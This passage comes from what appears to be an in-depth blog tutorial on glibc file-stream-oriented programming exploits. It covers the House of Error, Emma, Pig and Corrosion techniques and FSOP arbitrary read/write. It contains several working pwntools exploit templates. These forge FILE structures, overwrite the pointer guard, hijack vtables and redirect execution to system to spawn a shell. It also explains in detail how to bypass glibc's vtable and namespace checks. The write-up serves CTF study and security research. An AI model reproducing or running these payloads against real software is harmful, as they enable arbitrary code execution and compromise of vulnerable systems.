	_mode = 192
	vtable = 0xd8
	_next = 0xe0 #bc next is keyword
	bufloc = 240
	sizeloc = 248

pointer_guard = libc.address - 0x2890 #null this
at_address = libc.sym.initial+24
mangled_fake_fn = rol(libc.sym.system, 0x11, word_size=64)
_IO_mem_jumps = libc.address + 0x1d67b0

fake_file = flat({
	File.flags: 1,
	File._IO_write_base: 0x0, #written into bufloc
	File._IO_write_ptr: mangled_fake_fn, #written into sizeloc;
	#since write_base is 0 we don't need to add it to sizeloc
	File._lock: heap, # always needs to point to *address = NULL
	File._wide_data: heap,
	File.vtable: _IO_mem_jumps+8*7, # adjust offset as needed
	File.bufloc: pointer_guard,
	File.sizeloc: at_address, 
	
}, filler = b'\x00', word_size=64)

chunk_size = 0x1e1
payload = p64(0x0)*3 + p64(chunk_size) + fake_file

p.sendline(payload)
p.interactive()

```


#### Method 2

The second one is corrupting the pointer guard in TLS with a value of &_IO_vtable_check ([effectively bypassing the first check](/writeup-blog/research/fsop/#first-check)) and then overwriting a vtable a controlled address, allowing us to do something similar to 2.23 exploits.

---

The issue is we can't have `__run_exit_handlers` running before `_IO_cleanup`, since we mauled the pointer guard, and it's going to crash...

Normally, that's the order the functions are called.

The PoC inside of the repo for this overwrites `strlen`'s GOT with `_IO_cleanup` precisely for this reason. The chain in order to trigger `strlen` in the first place is `__stack_chk_fail` -> `__fortify_fail` -> `__libc_message` -> `strlen`.

But if we start targeting GOT entries I don't see any reason to pursue FSOP; Even if there isn't any functional one_gadget. And you would also need to know the PIE address and to have partial RelRO for a GOT overwrite.

---

So what I chose to do is use the second write to overwrite the fake file's vtable instead, allowing us to do something similar to 2.23 exploits. For this a heap leak is necessary.

Since `_IO_mem_sync` overwrites the vtable now, the next time the `__uflow` will trigger the `__uflow` slot, it will jump into our system function. Since the pointer guard is overwritten, you can see `_IO_vtable_check` exits early successfully!

![screenshot](first_check.png#center)

But, `fgets` zeroes bit 0x20 of the first byte by doing `& 0xdf` on it.

```c
old_error = fp->_flags & _IO_ERR_SEEN;
fp->_flags &= ~_IO_ERR_SEEN;
```

So we can't have any lowercase characters, or '/' or ' ', which are `0x2f`, respectively `0x20`. For this issue, I sent a newline as the first byte, since `0x0a` passes this, and system resolves it.

Then, it also does an ` & 0xf7` on the second byte, so we can't have '/'. 

But `0x20 & 0xf7` is still `0x20`. So a space works here. 

That means the final working argument is "\n sh".

After that, execution is redirected to system! 

#### Template

```python
class File:
	flags = 0x0
	_IO_read_ptr = 8
	_IO_read_end = 16
	_IO_read_base = 24
	_IO_write_base = 32
	_IO_write_ptr = 40
	_IO_write_end = 48
	_IO_buf_base = 56
	_IO_buf_end = 64
	_chain = 104
	_lock = 136
	_offset = 144
	_wide_data = 160
	_mode = 192
	vtable = 0xd8
	_next = 0xe0 #bc next is keyword
	bufloc = 240
	sizeloc = 248

pointer_guard = libc.address - 0x2890 
# this time, bypass flag == &_IO_vtable_check check

_IO_mem_jumps = libc.address + 0x1d67b0

fake_file_addr = 0x2c0 + heap
fake_file_vtable = fake_file_addr + File.vtable

fake_file = flat({
	#this way flag works, lol
	File.flags: '\x0a sh',
	File._IO_write_base: libc.sym._IO_vtable_check, #written into bufloc
	File._IO_write_ptr: fake_file_addr + File.sizeloc + 8 - 40 + libc.sym._IO_vtable_check, #written into sizeloc;
	#value of second write it _IO_write_ptr - _IO_write_base
	#we're targeting stderr's overflow in fflush, thats why -0x18
	File._lock: heap, # always needs to point to *address = NULL
	File._wide_data: heap,
	File.vtable: _IO_mem_jumps+8*7, # adjust offset as needed
	File.bufloc: pointer_guard,
	File.sizeloc: fake_file_vtable, 
	File.sizeloc+8: libc.sym.system,
	
}, filler = b'\x00', word_size=64)

chunk_size = 0x1e1
payload = p64(0x0)*3 + p64(chunk_size) + fake_file

p.sendline(payload)
p.interactive()

```

#### House of Error

First, I'll cover the ideas mentioned in the repo, and then I'll provide my own interpretation of this exploit.

This is the actual "House" exploit for this technique; It only requires a libc leak and a heap overflow.

First, this assumes the binary is using PIE, otherwise `stderr` will land on bss.

This time, a largebin attack is being used to overwrite `stderr` to point to a fake FILE stream on the heap.

Once again, we're using `_IO_mem_sync`, and here is what we are going to do with our two writes:

- Overwrite pointer guard with `&_IO_vtable_check` to bypass `_IO_vtable_check`

- Modify LSB of `stderr` to point to *another* crafted FILE stream on the heap.


The original exploit is triggered by `fflush(stderr)`; our crafted second FILE can just have a `system` pointer in place of a vtable field, since we bypassed `_IO_vtable_check` with the first write. One way to trigger `fflush` is through `__malloc_assert`, although that isn't exploitable from version 2.36 onward, after the simplification of the function.

Since we don't have a heap leak, overwriting the LSB of `stderr` can allow us to shift the entire FILE (and hence its vtable) from `_IO_mem_jumps` to a fake one containing system - although it has to live in libc; but you'll see how we manage that in a second.


*But*, there are some issues here. First, the version limitation (< 2.36), and second, overwriting `stderr`, which isn't always going to be in libc.

---

#### Updated House of Error

So once again, I took the liberty to update the House exploit to work on 2.44 as well. The core idea is similar to the one above.

The way I chose to do this is through `_IO_cleanup`'s flushing:

```c
for (fp = (FILE *) _IO_list_all; fp != NULL; fp = fp->_chain)
    {
      run_fp = fp;
      _IO_flockfile (fp);

      if (((fp->_mode <= 0 && fp->_IO_write_ptr > fp->_IO_write_base)
	   || (_IO_vtable_offset (fp) == 0
	       && fp->_mode > 0 && (fp->_wide_data->_IO_write_ptr
				    > fp->_wide_data->_IO_write_base))
	   )
	  && _IO_OVERFLOW (fp, EOF) == EOF)
	result = EOF;

      _IO_funlockfile (fp);
      run_fp = NULL;
    }

```

The first fp here, as you can see, is `_IO_list_all`. Initially, this points to `_IO_2_1_stderr_`. 

I leveraged the largebin attack to overwrite `_IO_2_1_stderr_`'s `_chain` field with our fake chunk's heap address.

(The said fake chunk starts at a heap address with the LSB `0x10`. This will be imporant in just a second.)

Also, I set the fake chunk's `_chain` to point back to `_IO_2_1_stderr_`, since we're not using any heap leaks.

So let's see how `_IO_list_all` looks after our first write:

![screenshot](err1.png#center)

And let's take a look at our fake FILE on the heap:

![screenshot](err3.png#center) 


Similarly to [Method 2](/writeup-blog/research/fsop/#method-2), I hijacked the overflow slot and had it jump into `_IO_mem_sync` again. Here's where it gets interesting:

- First write sets pointer guard to `_IO_vtable_check`

- Second write targets `_IO_2_1_stderr_`'s chain again; specifically its LSB. By setting `_IO_2_1_stderr_._chain - 7` to `system`, we're doing two things at once:

  - having `_IO_2_1_stderr_`'s `_chain` point to an address `0x10` bytes to the left of our fake file on the heap, since we NULLed its LSB.
  
  - writing the address of `system` somewhere in `libc`, which we can leverage as a fake vtable later.
  
After `_IO_mem_sync`, here is how `_IO_2_1_stderr_` looks like:

![screenshot](err2.png#center)
  
So now, we continue walking the fps through the `_chain` in `_IO_cleanup`. What's going to happen is it's going to try to flush `_IO_2_1_stderr_` again (since that's what we set fake FILE's `_chain` to), then it's going to follow its overwritten `_chain` and land into our fake file stream ` - 0x10`.

Except this time, the first `_IO_vtable_check` is defeated. So if we set the fake file stream - `0x10`'s vtable to where we wrote system before, in `_IO_2_1_stderr_._chain - 7`  (minus `0x18`, the overflow offset), it's just going to jump there, no questions asked!

Here is how it interprets the second fake FILE; and, as you can see, the vtable ends up jumping to system on overflow.

![screenshot](err4.png#center)


And since we used a largebin attack for this, we can assume the previous chunk is a guard chunk to prevent consolidation; we can modify its content to "/bin/sh", since that's where *fake file - 0x10*'s flags is going to land.

#### Template

```python
class File:
	flags = 0x0
	_IO_read_ptr = 8
	_IO_read_end = 16
	_IO_read_base = 24
	_IO_write_base = 32
	_IO_write_ptr = 40
	_IO_write_end = 48
	_IO_buf_base = 56
	_IO_buf_end = 64
	_chain = 104
	_lock = 136
	_offset = 144
	_wide_data = 160
	_freeres_list = 168
	_mode = 192
	vtable = 0xd8
	bufloc = 240
	sizeloc = 248
	
class File_offset:
	def __init__(self, base=0):
		self.base = base
	def __getattr__(self, name):
		return getattr(File, name) + self.base
	
_IO_mem_jumps = libc.address + 0x1d67b0
libc_null_ptr = libc.sym._IO_2_1_stderr_+8
#overwrite _IO_2_1_stderr_'s _chain 
#-> first fake file vtable _IO_mem_sync

#write 1: ptr guard
#have second _chain still point to _IO_2_1_stderr_
#write 2: _IO_2_1_stderr_'s _chain again, this time only LSB

#chunk's metadata counts as park of the fake file
#-> so subtract 0x10 from fields
#when refering to the second file, fake file - 0x10, subtract ANOTHER 0x10 from fields

f = File_offset(-0x10)

fake_file = flat({
	#to trigger fflush on the second fake file
	f._IO_write_ptr - 0x10: 1,
	f._IO_write_base: libc.sym._IO_vtable_check, #written into bufloc
	f._IO_write_ptr: libc.sym._IO_vtable_check + libc.sym.system, #written into sizeloc;
	f._chain: libc.sym._IO_2_1_stderr_,
	f._lock - 0x10: libc_null_ptr, # just needs to be null
	f._lock: libc_null_ptr, # null
	f._freeres_list: libc_null_ptr, # null
	#fake file 2's vtable
	f.vtable-0x10: libc.sym._IO_2_1_stderr_+File._chain-7-0x18, #we already wrote system here.
	f.vtable: _IO_mem_jumps + 8*9, #overflow->mem_sync
	f.bufloc: pointer_guard,
	#overwrite LSB & write system
	f.sizeloc: libc.sym._IO_2_1_stderr_+File._chain-7
}, filler = b'\x00', word_size=64)

edit(large2, fake_file)
#trigger exit/return
p.interactive()
```

Just don't forget these exploits when the `WJUMP` gets patched ;)

### House of Emma

Before diving into this section, I suggest reading the [House of Apple 2](/writeup-blog/research/fsop/#house-of-apple-2) again and making sure you understand it fully.

This technique was discovered in 2021 and published [here](https://bbs.kanxue.com/thread-270429-1.htm).

#### _IO_cookie_file

We're going to talk about a new type of FILE structure: the `_IO_cookie_file`. I mentioned this above briefly, when I said its `__fileno` field is `-2`, and that for this FILE type, we write all the I/O functions ourselves.

```c
/* Special file type for fopencookie function.  */
struct _IO_cookie_file
{
  struct _IO_FILE_plus __fp;
  void *__cookie;
  cookie_io_functions_t __io_functions;
};

```

We can create such a FILE through the `fopencookie` function.

```c
extern FILE *fopencookie (void *__restrict __magic_cookie,
			  const char *__restrict __modes,
			  cookie_io_functions_t __io_funcs)
			  
```

This requires a `void*` pointer for the cookie, a `const char* mode` (like the `fopen` modes, for example "rw"), and a struct of four function pointers:

```c
typedef struct _IO_cookie_io_functions_t
{
  cookie_read_function_t *read;		/* Read bytes.  */
  cookie_write_function_t *write;	/* Write bytes.  */
  cookie_seek_function_t *seek;		/* Seek/tell file position.  */
  cookie_close_function_t *close;	/* Close file.  */
} cookie_io_functions_t;

```

If you inspect the memory layout, you can see that they are consecutive in memory inside of the `_IO_cookie_file` struct:

```zsh {linenos=false}
pwndbg> ptype /o struct _IO_cookie_file
/* offset      |    size */  type = struct _IO_cookie_file {
/*      0      |     224 */    struct _IO_FILE_plus {
/*      0      |     216 */        FILE file;
/*    216      |       8 */        const _IO_jump_t *vtable;

                                   /* total size (bytes):  224 */
                               } __fp;
/*    224      |       8 */    void *__cookie;
/*    232      |      32 */    cookie_io_functions_t __io_functions;

                               /* total size (bytes):  264 */
                             }
```

The `__cookie` field is used as a way to carry a state between calls. Like, how many total bytes have gone through the stream, if you want to keep track of that.

If you don't need to, you can just pass NULL to it and it should be fine.

```c

int main()
{
    cookie_io_functions_t funcs = {
        .read = NULL,
        .write = my_write,
        .seek = my_seek,
        .close = my_close,
    };
    
    FILE *f = fopencookie(NULL, "w", funcs);

}

```

This `_IO_cookie_file`'s vtable is `_IO_cookie_jumps`; it looks just like `_IO_file_jumps`, excepting the *read*, *write*, *seek* and *close* fields:

```c
static const struct _IO_jump_t _IO_cookie_jumps libio_vtable = {
  JUMP_INIT_DUMMY,
  JUMP_INIT(finish, _IO_file_finish),
  JUMP_INIT(overflow, _IO_file_overflow),
  JUMP_INIT(underflow, _IO_file_underflow),
  JUMP_INIT(uflow, _IO_default_uflow),
  JUMP_INIT(pbackfail, _IO_default_pbackfail),
  JUMP_INIT(xsputn, _IO_file_xsputn),
  JUMP_INIT(xsgetn, _IO_default_xsgetn),
  JUMP_INIT(seekoff, _IO_cookie_seekoff),
  JUMP_INIT(seekpos, _IO_default_seekpos),
  JUMP_INIT(setbuf, _IO_file_setbuf),
  JUMP_INIT(sync, _IO_file_sync),
  JUMP_INIT(doallocate, _IO_file_doallocate),
  JUMP_INIT(read, _IO_cookie_read),
  JUMP_INIT(write, _IO_cookie_write),
  JUMP_INIT(seek, _IO_cookie_seek),
  JUMP_INIT(close, _IO_cookie_close),
  JUMP_INIT(stat, _IO_default_stat),
  JUMP_INIT(showmanyc, _IO_default_showmanyc),
  JUMP_INIT(imbue, _IO_default_imbue),
};

```

Now let's look at `_IO_cookie_read`:

```c
static ssize_t
_IO_cookie_read (FILE *fp, void *buf, ssize_t size)
{
  struct _IO_cookie_file *cfile = (struct _IO_cookie_file *) fp;
  cookie_read_function_t *read_cb = cfile->__io_functions.read;
#ifdef PTR_DEMANGLE
  PTR_DEMANGLE (read_cb);
#endif

  if (read_cb == NULL)
    return -1;

  return read_cb (cfile->__cookie, buf, size);
}

```

What this does is it takes the `__io_functions.read` field out of the `_IO_cookie_file`, *demangles* it, and calls it. It also uses `cfile->__cookie` as the first parameter, so we can easily pop a shell using system("/bin/sh").

No vtable check, but just like with the `_IO_mem_sync` primitives, we do have to bypass the pointer guard demangling.

Alright, so what that means to us is that we need two writes:

- `pointer_guard`

- `stderr`, to redirect to `_IO_cookie_jumps` + offset

This means instead of just one largebin attack, we'll have to do two of them.

Doesn't seem that complicated, after going through the `_IO_mem_sync` chapter, right? 

For the PoC I'll assume a House of Kiwi environment, triggering the exploit through `malloc_printerr` -> `_IO_default_xsputn`. But this isn't required; the exploit still stands after 2.36.

And for simplicity I won't include the part where the the pointer guard is nulled. It's just a second largebin attack, exactly like the one you have to do in order to overwrite `stderr`. All you have to do before it is restore the correct largebin pointers.

#### Template

```python
class File:
	flags = 0x0
	_IO_read_ptr = 8
	_IO_read_end = 16
	_IO_read_base = 24
	_IO_write_base = 32
	_IO_write_ptr = 40
	_IO_write_end = 48
	_IO_buf_base = 56
	_IO_buf_end = 64
	_chain = 104
	_fileno = 112
	_lock = 136
	_offset = 144
	_wide_data = 160
	_mode = 192
	vtable = 0xd8
	cookie = 224
	cookie_read_function_t = 232
	
class File_offset:
	def __init__(self, base=0):
		self.base = base
	def __getattr__(self, name):
		return getattr(File, name) + self.base
		
mangled_fake_fn = rol(libc.sym.system, 0x11, word_size=64)

f = File_offset(-0x10)

fake_stderr = flat({
	f._lock: heap+0x10, #lock
	f.vtable: libc.sym._IO_cookie_jumps + 8*7, #xsputn->read
	f.cookie: next(libc.search(b'/bin/sh')), 
	f.cookie_read_function_t: mangled_fake_fn,	
	
}, filler = b'\x00', word_size=64)

# overwrite pointer_guard with another largebin attack...

edit(smallest, fake_stderr)

#overwrite top chunk size, like in House of Kiwi
edit(guard2, b'A' * 0x18 + p64(0xe0))
#trigger
malloc(12, 0x500)


```

---


### House of Pig

Originating from the the XCTF 2021 final, the name of this exploit stems from the challenge's name, House of Pig, created by the r3kapig team. 

You can look at this as an revamp of the `_IO_str_overflow` path, post 2.28. Since we can't just use the `__allocate_buffer` function anymore, we need to make use of what remains.

---

Let's look at `_IO_str_overflow` once more, except this time at the patched version of it:

```c
int
_IO_str_overflow (FILE *fp, int c)
{
  int flush_only = c == EOF;
  size_t pos;
  if (fp->_flags & _IO_NO_WRITES)
      return flush_only ? 0 : EOF;
  if ((fp->_flags & _IO_TIED_PUT_GET) && !(fp->_flags & _IO_CURRENTLY_PUTTING))
    {
      fp->_flags |= _IO_CURRENTLY_PUTTING;
      fp->_IO_write_ptr = fp->_IO_read_ptr;
      fp->_IO_read_ptr = fp->_IO_read_end;
    }
  pos = fp->_IO_write_ptr - fp->_IO_write_base;
  if (pos >= (size_t) (_IO_blen (fp) + flush_only))
    {
      if (fp->_flags & _IO_USER_BUF) /* not allowed to enlarge */
	return EOF;
      else
	{
	  char *new_buf;
	  char *old_buf = fp->_IO_buf_base;
	  size_t old_blen = _IO_blen (fp);
	  size_t new_size = 2 * old_blen + 100;
	  if (new_size < old_blen)
	    return EOF;
	  new_buf = malloc (new_size);
	  if (new_buf == NULL)
	    {
	      /*	  __ferror(fp) = 1; */
	      return EOF;
	    }
	  if (old_buf)
	    {
	      memcpy (new_buf, old_buf, old_blen);
	      free (old_buf);
	      /* Make sure _IO_setb won't try to delete _IO_buf_base. */
	      fp->_IO_buf_base = NULL;
	    }
	  memset (new_buf + old_blen, '\0', new_size - old_blen);
      ...
	}
    }
```

Since we control the `_IO_buf_base` and `_IO_buf_end` fields, we control the `new_size`, similarly to [the original _IO_str_overflow function](/writeup-blog/research/fsop/#_io_str_overflow). But as you can see, it's no longer going to invoke our arbitrary functions; instead, it's going to directly call `free` and `malloc`.

We can only control the size of the new chunk being allocated.

What House of Pig requires is that we previously place a `__free_hook` pointer in the tcache, so that when `malloc(newsize)` is called, it will create a new chunk on top of `__free_hook`, and copy the contents of `old_buf` (`_IO_buf_base`) into it. 

Then, it will immediately get triggered by the `free`.

Since `__free_hook` was removed in 2.34, the technique can be updated to instead overwrite a GOT entry.

The steps required by House of Pig are:

- [tcache stashing unlink attack](https://github.com/shellphish/how2heap/blob/master/glibc_2.35/tcache_stashing_unlink_attack.c) 

- largebin attack to place writeable address at `__free_hook` - 8

  - this prevents SEGFAULT in a security check of the stash unlink (`bck->fd = bin`)

- another largebin attack to overwrite `_IO_list_all`

- trigger stash unlink to put `__free_hook` at the start of tcache

Also, the original program used `calloc` to allocate memory. That's why we couldn't reclaim the tcache chunks directly and overwrite `__free_hook` normally; because `calloc` doesn't pull chunks out of the tcache. But `_IO_str_overflow` calls `malloc` of a chosen size for us.

I won't include a payload and a PoC for this because this article is already incredibly long. But it is explained in pretty great detail in [this medium article by ContentSombre](https://medium.com/@ContentSombre/linux-advanced-heap-exploitation-house-of-pig-full-poc-500a40763f63). So if you are interested, go check it out.

---

### House of Corrosion

The original [House of Corrosion](https://github.com/CptGibbon/House-of-Corrosion) exploit leveraged a couple of primitives in order to overwrite `stderr`. 

I won't get into the specifics that lead to the FILE getting corrupted, since as I said above, this article is getting really long and I want to keep it focused strictly on FSOP. But there are a couple of very interesting things I read in the article that I feel should be included.

After overwriting `stderr`, it simply followed the [`_IO_str_overflow`](/writeup-blog/research/fsop/#_io_str_overflow) codepath, as I briefly mentioned in that section.

However, as we saw in House of Pig above, starting from 2.29 the `__allocate_buffer` and `_free_buffer` were replaced with `malloc` and `free` calls. So the updated version of House of Corrosion abandons `_IO_str_overflow`.

#### Second check bypass

Instead of that, the exploit attempts bypassing the [second check](/writeup-blog/research/fsop/#second-check) instead, making overwriting `stderr`'s vtable directly possible. 

But... how? In this version `_dl_open_hook` was already removed from the check. Well, what the post focuses on is the `_dl_addr` function. 

This is going to require us to overwrite part of the `_rtld_global` struct, residing in the writable segment of the ld.so (unlike `_rtld_global_ro`, from the `rtld_active` check which is, well... ro).

As you definitely remember, the second check let us through if `l->l_ns != LM_ID_BASE`. `LM_ID_BASE` being 0 (default namespace). However, we can't just overwrite `l->l_ns` and the reason is this assert:

```c
# if IS_IN (rtld)
#  define GL(name) _rtld_local._##name
# else
#  define GL(name) _rtld_global._##name
# endif

struct link_map *
_dl_find_dso_for_object (const ElfW(Addr) addr)
{
  struct link_map *l;

  /* Find the highest-addressed object that ADDR is not below.  */
  for (Lmid_t ns = 0; ns < GL(dl_nns); ++ns)
    for (l = GL(dl_ns)[ns]._ns_loaded; l != NULL; l = l->l_next)
      if (addr >= l->l_map_start && addr < l->l_map_end
	  && (l->l_contiguous
	      || _dl_addr_inside_object (l, (ElfW(Addr)) addr)))
	{
	  assert (ns == l->l_ns);
	  return l;
	}
  return NULL;
}
rtld_hidden_def (_dl_find_dso_for_object);
```

Each namespace (ns) has its own linked list of `link_map`s. This function takes each namespace, and iterates through each's  linked list.

For each `link_map`, it also checks whether the `l_ns` field matches the ns it was taken from... not great for us.

But hope is not lost yet! 

If we overwrite `_rtld_global._dl_nns` instead, it's going to keep searching for the shared object in other namespaces as well.

Here is what the article suggests:

- copy `GL(dl_ns)[0]._ns_loaded` to `GL(dl_ns)[1]._ns_loaded`

- zero `GL(dl_ns)[0]._ns_loaded`, so it doesn't enter the search loop and exit early

- set the `l_ns` value of the libc linkmap to 1

We're already looking at four writes :)

But, interesting way to bypass `_IO_vtable_check`! I haven't seen anywhere before. It's not very efficient, but it's fun to see all of different the ways people got around the function's checks.

Again, I won't include a template for this exploit, especially since after all of these writes, it's just a fake vtable on the heap. I suggest checking out the [article yourself](https://github.com/CptGibbon/House-of-Corrosion) for more details.

---

## Conclusion

As you saw, there are a lot of ways to manipulate FILE structures, and a *lot* of them remain unpatched to this day. I'd say the most powerful by far are the House of Apple (requires heap and libc leaks & a heap write-where) and the lesser known House of Error (libc leak & heap write-where).

As a side note, all of the payloads I wrote for this section can be optimised by quite a lot. But I know overlapping the fields makes it much harder to understand. So I chose to leave them in this more expanded form. I'll leave the optimisation part to you :)

## Arbitrary read

If you understood how FILE reading and writing operations work, I'm guessing you've thought about how we can use FSOP for arbitrary reads and writes by hijacking the `_IO_buf_base`, `_IO_buf_end` or `_IO_write_base`, `_IO_write_ptr` pointers.

That's how FSOP is often used in exploits in order to leak libc addresses. 

The wrapper used for writing is `_IO_SYSWRITE`. And if you want to actually see anything, either corrupt `stdout` or a FILE stream with a `__fileno` 1.

`_IO_SYSWRITE` is not called directly, but through `new_do_write` (which annoyingly tries seeking).

```c
static
_IO_size_t
new_do_write (_IO_FILE *fp, const char *data, _IO_size_t to_do)
{
  _IO_size_t count;
  if (fp->_flags & _IO_IS_APPENDING)
    /* On a system without a proper O_APPEND implementation,
       you would need to sys_seek(0, SEEK_END) here, but is
       not needed nor desirable for Unix- or Posix-like systems.
       Instead, just indicate that offset (before and after) is
       unpredictable. */
    fp->_offset = _IO_pos_BAD;
  else if (fp->_IO_read_end != fp->_IO_write_base)
    {
      _IO_off64_t new_pos
	= _IO_SYSSEEK (fp, fp->_IO_write_base - fp->_IO_read_end, 1);
      if (new_pos == _IO_pos_BAD)
	return 0;
      fp->_offset = new_pos;
    }
  count = _IO_SYSWRITE (fp, data, to_do);
  ...
  
```

`new_do_write` is wrapped inside `_IO_do_write`:

```c
int
_IO_new_do_write (_IO_FILE *fp, const char *data, _IO_size_t to_do)
{
  return (to_do == 0
	  || (_IO_size_t) new_do_write (fp, data, to_do) == to_do) ? 0 : EOF;
}
libc_hidden_ver (_IO_new_do_write, _IO_do_write)

```

Let's see where this function is called!

The most well known place is the overflow function from the default overflow slot.

If you remember, in modern libc, since 2.37 with `__printf_buffer`'s debut, `__vfprintf_internal` has a couple of layers before calling any `_IO_jump_t` field:

- `__vfprintf_internal`

  - `__printf_buffer_puts`
    
    - `__printf_buffer_write` / `__printf_buffer_puts_1`
    
      - `Xprintf_buffer_write`
      
        - `Xprintf_buffer_flush`
        
          - `__printf_buffer_do_flush` (switch based on mode)
          
            - `__printf_buffer_flush_to_file` (for example)
            
              - `__overflow` slot
              
More on this process in the [House of Snake](/writeup-blog/research/fsop/#house-of-snake) section.

The old path was something like:

- `vfprintf`

  - `_IO_helper_overflow`
    
    - `_IO_XSPUTN`
    
      - `_IO_OVERFLOW`
      
        - `__overflow` slot
      
The point is, functions like `printf` end up calling overflow. Besides the `printf` family (and obviously `_IO_flush_all_lockp` on exit, but that's not really useful here), the `putc` family, `puts` family and `fwrite` also utilise `_IO_OVERFLOW`.


### _IO_new_file_overflow

```c
int
_IO_new_file_overflow (_IO_FILE *f, int ch)
{
  if (f->_flags & _IO_NO_WRITES) /* SET ERROR */
    {
      f->_flags |= _IO_ERR_SEEN;
      __set_errno (EBADF);
      return EOF;
    }
  /* If currently reading or no buffer allocated. */
  if ((f->_flags & _IO_CURRENTLY_PUTTING) == 0 || f->_IO_write_base == NULL)
    {
      /* Allocate a buffer if needed. */
      if (f->_IO_write_base == NULL)
	{
	  _IO_doallocbuf (f);
	  _IO_setg (f, f->_IO_buf_base, f->_IO_buf_base, f->_IO_buf_base);
	}
      /* Otherwise must be currently reading.
	 If _IO_read_ptr (and hence also _IO_read_end) is at the buffer end,
	 logically slide the buffer forwards one block (by setting the
	 read pointers to all point at the beginning of the block).  This
	 makes room for subsequent output.
	 Otherwise, set the read pointers to _IO_read_end (leaving that
	 alone, so it can continue to correspond to the external position). */
      if (__glibc_unlikely (_IO_in_backup (f)))
	{
	  size_t nbackup = f->_IO_read_end - f->_IO_read_ptr;
	  _IO_free_backup_area (f);
	  f->_IO_read_base -= MIN (nbackup,
				   f->_IO_read_base - f->_IO_buf_base);
	  f->_IO_read_ptr = f->_IO_read_base;
	}

      if (f->_IO_read_ptr == f->_IO_buf_end)
        f->_IO_read_end = f->_IO_read_ptr = f->_IO_buf_base;
      f->_IO_write_ptr = f->_IO_read_ptr;
      f->_IO_write_base = f->_IO_write_ptr;
      f->_IO_write_end = f->_IO_buf_end;
      f->_IO_read_base = f->_IO_read_ptr = f->_IO_read_end;

      f->_flags |= _IO_CURRENTLY_PUTTING;
      if (f->_mode <= 0 && f->_flags & (_IO_LINE_BUF | _IO_UNBUFFERED))
	f->_IO_write_end = f->_IO_write_ptr;
    }
  if (ch == EOF)
    return _IO_do_write (f, f->_IO_write_base,
			 f->_IO_write_ptr - f->_IO_write_base);
  if (f->_IO_write_ptr == f->_IO_buf_end ) /* Buffer is really full */
    if (_IO_do_flush (f) == EOF)
      return EOF;
  *f->_IO_write_ptr++ = ch;
  
```

What we should particularly satisfy:

- `_fileno` = 1

- `!(_flags & _IO_NO_WRITES)`

- `_flags & _IO_CURRENTLY_PUTTING`

- `_IO_write_base` to start of leak, `_IO_write_ptr` to end.

- `_IO_read_end == _IO_write_base`

  - to avoid seeking in `new_do_write` 
  
  - seeking stdout will fail and return early

- `lock` is a valid address

### _IO_do_flush 

As you saw, the overflow function above also calls `_IO_do_flush`. 

```c
#define _IO_do_flush(_f) \
  ((_f)->_mode <= 0							      \
   ? _IO_do_write(_f, (_f)->_IO_write_base,				      \
		  (_f)->_IO_write_ptr-(_f)->_IO_write_base)		      \
   : _IO_wdo_write(_f, (_f)->_wide_data->_IO_write_base,		      \
		   ((_f)->_wide_data->_IO_write_ptr			      \
		    - (_f)->_wide_data->_IO_write_base)))
```

And `_IO_do_flush` also issues a call to `_IO_do_write`.

The `_IO_do_flush` macro is also called by `_IO_new_file_close_it`, `_IO_new_file_finish` and `_IO_new_file_sync`. Not particularly useful since they're part of the finish sequence. That's why overflow is normally targeted.

### Just one byte?

Sometimes we can only write one null byte arbitrarily, rather than an entire address. 

This can still be leveraged in order to leak libc addresses; if we corrupt the LSB of the `_IO_write_base`, it will start printing addresses before the actual buffer. And since on most CTF challenges, the stdout buffer is just `shortbuf`, it will print the libc pointers from the FILE structure before the field.


---

## Arbitrary write

You remember that when  `_IO_read_ptr` passes `_IO_read_end`, it means we completed reading what we have stored in our buffer, and a syscall to read will be issued.

So this time, we're hijacking the `_IO_SYSREAD` function's parameters. We're going to look at where this is getting called. Also keep in mind, the FILE we need to mess with is either `stdin` or a FILE where we managed to set the `__fileno` field to 0.

You also remember `__underflow`. What this function does is check whether it's time to refill. This doesn't actually consume any bytes from the read buffer (by this I mean it doesn't increment the `_IO_read_ptr`). It just checks if all is well, and if not, refills it by calling `_IO_SYSREAD`.

(Don't confuse it with `__uflow`, which calls `__underflow` and then returns `*(char)fp->_IO_read_ptr++;`. That function *does* consume a byte out of the read buffer, and it's the what's actually used by input functions like `getc`.)

How is the `__underflow` slot reached you ask? I discussed it in a lot of detail [above](/writeup-blog/research/fsop/#getc-internal-layers), but the general chain is:

  - `__vfscanf_internal -> inchar`/`getc`/`getchar`
  
    - `_IO_getc_unlocked` (macro)
    
      - `__getc_unlocked_body` (macro, check `_IO_read_ptr >= IO_read_end`)
  
        - `__uflow` (function named like slot)
  
          - `_IO_default_uflow` (actual `__uflow` slot)
    
            - `_IO_new_file_underflow` (`__underflow` slot)

### _IO_new_file_underflow

Let's look at the function `_IO_file_underflow`:

```c
int
_IO_new_file_underflow (_IO_FILE *fp)
{
  _IO_ssize_t count;
#if 0
  /* SysV does not make this test; take it out for compatibility */
  if (fp->_flags & _IO_EOF_SEEN)
    return (EOF);
#endif

  if ((fp->_flags & _IO_NO_READS))
    {
      fp->_flags |= _IO_ERR_SEEN;
      __set_errno (EBADF);
      return EOF;
    }
  if (fp->_IO_read_ptr < fp->_IO_read_end)
    return *(unsigned char *) fp->_IO_read_ptr;

  if (fp->_IO_buf_base == NULL)
    {
      /* Maybe we already have a push back pointer.  */
      if (fp->_IO_save_base != NULL)
	{
	  free (fp->_IO_save_base);
	  fp->_flags &= ~_IO_IN_BACKUP;
	}
      _IO_doallocbuf (fp);
    }

  /* Flush all line buffered files before reading. */
  /* FIXME This can/should be moved to genops ?? */
  if (fp->_flags & (_IO_LINE_BUF|_IO_UNBUFFERED))
    {
#if 0
      _IO_flush_all_linebuffered ();
#else
      /* We used to flush all line-buffered stream.  This really isn't
	 required by any standard.  My recollection is that
	 traditional Unix systems did this for stdout.  stderr better
	 not be line buffered.  So we do just that here
	 explicitly.  --drepper */
      _IO_acquire_lock (_IO_stdout);

      if ((_IO_stdout->_flags & (_IO_LINKED | _IO_NO_WRITES | _IO_LINE_BUF))
	  == (_IO_LINKED | _IO_LINE_BUF))
	_IO_OVERFLOW (_IO_stdout, EOF);

      _IO_release_lock (_IO_stdout);
#endif
    }

  _IO_switch_to_get_mode (fp);

  /* This is very tricky. We have to adjust those
     pointers before we call _IO_SYSREAD () since
     we may longjump () out while waiting for
     input. Those pointers may be screwed up. H.J. */
  fp->_IO_read_base = fp->_IO_read_ptr = fp->_IO_buf_base;
  fp->_IO_read_end = fp->_IO_buf_base;
  fp->_IO_write_base = fp->_IO_write_ptr = fp->_IO_write_end
    = fp->_IO_buf_base;
    
  // here is what we care about:

